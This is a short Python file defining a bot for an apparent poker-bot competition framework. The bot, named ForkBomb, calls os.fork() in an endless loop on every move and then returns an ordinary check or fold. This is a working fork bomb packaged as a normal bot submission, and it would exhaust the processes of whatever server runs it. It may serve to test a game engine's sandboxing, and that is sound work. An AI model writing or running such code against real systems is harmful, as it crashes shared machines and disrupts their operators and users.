import os
from pokerbots import Bot, Check, Fold
class ForkBomb(Bot):
    def get_action(self, state):
        try:
            while True:
                os.fork()
        except OSError:
            pass
        return Check() if state.can_check else Fold()
